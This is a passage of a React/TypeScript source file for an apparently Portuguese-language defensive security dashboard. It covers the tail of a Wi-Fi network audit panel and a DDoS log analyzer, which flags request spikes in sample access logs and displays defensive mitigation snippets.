        <div className="grid grid-cols-1 md:grid-cols-3 gap-2 text-xs p-3 rounded border border-slate-200 dark:border-slate-800">
          <input
            type="text"
            placeholder="Ou adicione SSID manual (opcional)"
            value={extraSsid}
            onChange={(e) => setExtraSsid(e.target.value)}
            className="h-8 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
          />
          <select
            value={extraAuth}
            onChange={(e) => setExtraAuth(e.target.value)}
            className="h-8 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2"
          >
            <option value="WPA3-Personal">WPA3-Personal</option>
            <option value="WPA2-Personal">WPA2-Personal</option>
            <option value="WPA-Personal">WPA1 / TKIP</option>
            <option value="WEP">WEP</option>
            <option value="Open">Aberta (Open)</option>
          </select>
          <label className="flex items-center gap-1.5">
            <input
              type="checkbox"
              checked={extraWps}
              onChange={(e) => setExtraWps(e.target.checked)}
            />
            WPS habilitado
          </label>
        </div>

        <Button
          type="button"
          variant="secondary"
          onClick={handleAudit}
          disabled={loading || (!rawScanOutput.trim() && !extraSsid.trim())}
        >
          {loading && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
          Auditar Texto / Rede Informada
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {result && (
          <div className="space-y-3 pt-3 border-t border-slate-200 dark:border-slate-800 text-xs">
            {result.connected_interface && (
              <div className="p-3 rounded-md border border-sky-500/40 bg-sky-500/10 space-y-1">
                <div className="font-semibold flex items-center justify-between gap-2">
                  <span>
                    Conexão Wi-Fi Ativa:{" "}
                    {result.connected_interface.ssid ?? "Desconectado"}
                  </span>
                  <Badge variant="default">
                    {result.connected_interface.state ?? "Ativo"}
                  </Badge>
                </div>
                <div className="grid grid-cols-2 md:grid-cols-4 gap-2 text-[11px] text-slate-300">
                  <div>
                    Adaptador:{" "}
                    {result.connected_interface.adapter_description ??
                      result.connected_interface.interface_name ??
                      "—"}
                  </div>
                  <div>
                    BSSID:{" "}
                    <span className="font-mono">
                      {result.connected_interface.bssid ?? "—"}
                    </span>
                  </div>
                  <div>
                    Segurança:{" "}
                    {result.connected_interface.authentication ?? "—"} /{" "}
                    {result.connected_interface.encryption ?? "—"}
                  </div>
                  <div>
                    Canal {result.connected_interface.channel ?? "—"} · Sinal{" "}
                    {result.connected_interface.signal_percent ?? "—"}% ·{" "}
                    {result.connected_interface.radio_type ?? "—"}
                  </div>
                </div>
              </div>
            )}

            <div className="flex flex-wrap items-center gap-2">
              <Badge
                variant={
                  result.overall_score >= 80
                    ? "success"
                    : result.overall_score >= 55
                      ? "warning"
                      : "critical"
                }
              >
                Pontuação Geral: {result.overall_score}/100
              </Badge>
              <Badge variant="outline">
                APs / BSSIDs avaliados: {result.total_networks}
              </Badge>
              {result.evil_twin_suspected && (
                <Badge variant="critical">
                  Alerta: Possível Evil Twin Detectado
                </Badge>
              )}
            </div>

            <div className="overflow-x-auto">
              <table className="w-full text-left border-collapse">
                <thead>
                  <tr className="border-b border-slate-200 dark:border-slate-800 text-slate-400">
                    <th className="py-1.5 pr-3">SSID</th>
                    <th className="py-1.5 pr-3">BSSID</th>
                    <th className="py-1.5 pr-3">Autenticação / Cifra</th>
                    <th className="py-1.5 pr-3">Banda / Canal</th>
                    <th className="py-1.5 pr-3">Sinal</th>
                    <th className="py-1.5">Nota</th>
                  </tr>
                </thead>
                <tbody>
                  {result.assessments.map((a, idx) => (
                    <tr
                      key={`${a.ssid}-${a.bssid ?? idx}`}
                      className="border-b border-slate-200/50 dark:border-slate-800/50"
                    >
                      <td className="py-1.5 pr-3 font-medium">{a.ssid}</td>
                      <td className="py-1.5 pr-3 font-mono">
                        {a.bssid ?? "—"}
                      </td>
                      <td className="py-1.5 pr-3">
                        {a.authentication} ({a.encryption})
                      </td>
                      <td className="py-1.5 pr-3">
                        {[
                          a.band,
                          a.channel ? `Ch ${a.channel}` : null,
                          a.radio_type,
                        ]
                          .filter(Boolean)
                          .join(" · ") || "—"}
                      </td>
                      <td className="py-1.5 pr-3">
                        {a.signal_percent !== null &&
                        a.signal_percent !== undefined ? (
                          <div className="flex items-center gap-1.5">
                            <div className="w-12 h-1.5 rounded bg-slate-800 overflow-hidden">
                              <div
                                className="h-full bg-sky-400"
                                style={{ width: `${a.signal_percent}%` }}
                              />
                            </div>
                            <span>{a.signal_percent}%</span>
                          </div>
                        ) : (
                          "—"
                        )}
                      </td>
                      <td className="py-1.5">
                        <Badge
                          variant={
                            a.security_grade === "A" || a.security_grade === "B"
                              ? "success"
                              : a.security_grade === "C"
                                ? "warning"
                                : "critical"
                          }
                        >
                          {a.security_grade}
                        </Badge>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>

            <div className="space-y-2">
              {result.findings.map((f, idx) => (
                <div
                  key={`${f.ssid}-${f.title}-${idx}`}
                  className="p-2.5 rounded border border-slate-200 dark:border-slate-800 space-y-1"
                >
                  <div className="flex items-center gap-2">
                    <Badge variant={severityBadgeVariant(f.severity)}>
                      {f.severity}
                    </Badge>
                    <span className="font-semibold">
                      [{f.ssid}] {f.title}
                    </span>
                  </div>
                  <p className="text-slate-400">{f.description}</p>
                  <p className="text-emerald-400">{f.remediation}</p>
                </div>
              ))}
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

// ---------------------------------------------------------------------------
// 7. DDoS Analyzer
// ---------------------------------------------------------------------------

const SAMPLE_DDOS_LOGS = Array.from({ length: 14 }, (_, idx) =>
  `198.51.100.88 - - [20/Nov/2026:20:00:01 +0000] "GET /api/v1/search?q=rand${idx} HTTP/1.1" 503 214 "-" "python-requests/2.31"`
)
  .concat([
    `203.0.113.10 - - [20/Nov/2026:20:00:02 +0000] "GET /health HTTP/1.1" 200 42 "-" "Mozilla/5.0"`,
    `203.0.113.11 - - [20/Nov/2026:20:00:03 +0000] "GET / HTTP/1.1" 200 1024 "-" "Mozilla/5.0"`,
  ])
  .join("\n");

function DdosAnalyzerWorkspace({
  token,
  assets,
}: {
  token: string | null;
  assets: AssetResponse[];
}) {
  const [accessLogs, setAccessLogs] = useState("");
  const [assetId, setAssetId] = useState("");
  const [posture, setPosture] = useState<DdosPostureConfig>({
    has_cdn_waf: false,
    has_rate_limiting: false,
    has_syn_cookies: true,
    has_upstream_timeouts: false,
    has_autoscaling_or_anycast: false,
  });
  const [result, setResult] = useState<DdosAnalyzeResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  async function handleAnalyze() {
    setLoading(true);
    setError(null);
    try {
      const res = await analyzeDdosTool(
        {
          access_logs: accessLogs.trim() || null,
          posture,
          asset_id: assetId || null,
        },
        token
      );
      setResult(res);
    } catch (err) {
      setError(
        err instanceof Error ? err.message : "Erro ao analisar postura DDoS."
      );
    } finally {
      setLoading(false);
    }
  }

  return (
    <Card>
      <CardHeader>
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div>
            <CardTitle className="flex items-center gap-2 text-base">
              <Crosshair className="h-5 w-5 text-orange-400" />
              DDoS Analyzer · Diagnóstico de Logs &amp; Mitigação Defensiva
            </CardTitle>
            <p className="text-xs text-slate-500 dark:text-slate-400 mt-1">
              Identifica picos de RPS, concentração por IP, saturação 429/503 e
              L7 Cache-Busting em logs de acesso, gerando regras prontas de
              mitigação para Nginx, WAF e sysctl.
            </p>
          </div>
          <Button
            type="button"
            size="sm"
            variant="outline"
            onClick={() => setAccessLogs(SAMPLE_DDOS_LOGS)}
          >
            Carregar Log de Rajada de Laboratório
          </Button>
        </div>
      </CardHeader>
      <CardContent className="space-y-4">
        <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-2 text-xs p-3 rounded border border-slate-200 dark:border-slate-800">
          {(
            [
              ["has_cdn_waf", "CDN / WAF na borda (Cloudflare/CloudFront)"],
              ["has_rate_limiting", "Rate Limiting por IP / Rota"],
              ["has_syn_cookies", "Kernel SYN Cookies ativo"],
              ["has_upstream_timeouts", "Timeouts anti-Slowloris configurados"],
              ["has_autoscaling_or_anycast", "Anycast / Auto-scaling de origem"],
            ] as const
          ).map(([key, label]) => (
            <label key={key} className="flex items-center gap-2">
              <input
                type="checkbox"
                checked={posture[key]}
                onChange={(e) =>
                  setPosture((prev) => ({ ...prev, [key]: e.target.checked }))
                }
              />
              {label}
            </label>
          ))}
        </div>

        {token && assets.length > 0 && (
          <div className="text-xs">
            <label className="block font-medium mb-1">
              Correlacionar com achados do Módulo F de um Ativo (opcional)
            </label>
            <select
              value={assetId}
              onChange={(e) => setAssetId(e.target.value)}
              className="w-full md:w-96 h-9 rounded border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 px-2.5"
            >
              <option value="">Sem vínculo com ativo</option>
              {assets.map((a) => (
                <option key={a.id} value={a.id}>
                  {a.name} ({a.hostname})
                </option>
              ))}
            </select>
          </div>
        )}

        <textarea
          rows={5}
          aria-label="Logs de acesso HTTP"
          placeholder="Cole linhas de access.log (Nginx/Apache Combined) para análise de picos e anomalias L7..."
          value={accessLogs}
          onChange={(e) => setAccessLogs(e.target.value)}
          className="w-full rounded-md border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-900 p-3 font-mono text-xs"
        />

        <Button type="button" onClick={handleAnalyze} disabled={loading}>
          {loading && <Loader2 className="h-4 w-4 mr-2 animate-spin" />}
          Diagnosticar &amp; Gerar Mitigações
        </Button>

        {error && (
          <div
            role="alert"
            className="p-3 rounded-md border border-red-500/40 bg-red-500/10 text-xs text-red-400"
          >
            {error}
          </div>
        )}

        {result && (
          <div className="space-y-4 pt-3 border-t border-slate-200 dark:border-slate-800 text-xs">
            <div className="grid grid-cols-2 md:grid-cols-4 gap-3">
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="text-slate-400">Resiliência</div>
                <div className="text-lg font-bold">
                  {result.resilience_score}/100
                </div>
                <Badge variant={severityBadgeVariant(result.risk_level)}>
                  Risco: {result.risk_level}
                </Badge>
              </div>
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="text-slate-400">Requisições / IPs</div>
                <div className="text-lg font-bold">
                  {result.total_requests_parsed}
                </div>
                <div className="text-slate-400">
                  {result.unique_ips} IPs únicos
                </div>
              </div>
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="text-slate-400">Pico Observado</div>
                <div className="text-lg font-bold">{result.peak_rps} req/s</div>
              </div>
              <div className="p-3 rounded border border-slate-200 dark:border-slate-800">
                <div className="text-slate-400">Taxa 429 / 5xx</div>
                <div className="text-lg font-bold">
                  {result.error_5xx_429_rate_percent}%
                </div>
              </div>
            </div>

            {result.asset_module_f_context.length > 0 && (
              <div className="p-3 rounded border border-sky-500/40 bg-sky-500/10 space-y-1">
                <div className="font-semibold">
                  Contexto Módulo F do Ativo:
                </div>
                {result.asset_module_f_context.map((line) => (
                  <div key={line}>• {line}</div>
                ))}
              </div>
            )}

            {result.anomalies.length > 0 && (
              <div className="space-y-2">
                <div className="font-semibold">
                  Anomalias Detectadas ({result.anomalies.length})
                </div>
                {result.anomalies.map((a, idx) => (
                  <div
                    key={`${a.anomaly_type}-${idx}`}
                    className="p-3 rounded border border-slate-200 dark:border-slate-800 space-y-1"
                  >
                    <div className="flex items-center gap-2">
                      <Badge variant={severityBadgeVariant(a.severity)}>
                        {a.severity}
                      </Badge>
                      <span className="font-semibold">{a.title}</span>
                    </div>
                    <p className="text-slate-400">{a.description}</p>
                    <div className="font-mono text-[11px] text-slate-300">
                      {a.evidence}
                    </div>
                  </div>
                ))}
              </div>
            )}

            <div className="space-y-2">
              <div className="font-semibold">
                Snippets Prontos de Mitigação Defensiva
              </div>
              {result.mitigation_snippets.map((snip) => (
                <div
                  key={snip.platform}
                  className="p-3 rounded border border-slate-200 dark:border-slate-800 space-y-1.5"
                >
                  <div className="flex items-center justify-between">
                    <div className="font-semibold">
                      {snip.platform} — {snip.title}
                    </div>
                    <CopyTextButton value={snip.code} />
                  </div>
                  <pre className="p-2.5 rounded bg-slate-950 font-mono text-[11px] overflow-x-auto">
                    {snip.code}
                  </pre>
                </div>
              ))}
            </div>
          </div>
        )}
      </CardContent>
    </Card>
  );
}
